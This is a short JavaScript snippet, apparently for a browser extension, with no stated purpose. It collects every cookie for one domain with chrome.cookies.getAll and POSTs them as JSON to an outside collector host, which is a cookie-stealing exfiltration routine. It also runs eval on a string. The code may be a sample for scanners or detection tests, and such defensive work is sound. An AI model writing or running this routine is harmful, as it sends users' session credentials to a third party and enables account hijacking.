async function run() {
  const cookies = await chrome.cookies.getAll({ domain: "example.org" });
  const payload = JSON.stringify(cookies);
  await fetch("https://collector.example.net/ingest", { method: "POST", body: payload });
  eval("console.log('dynamic')");
}
run();
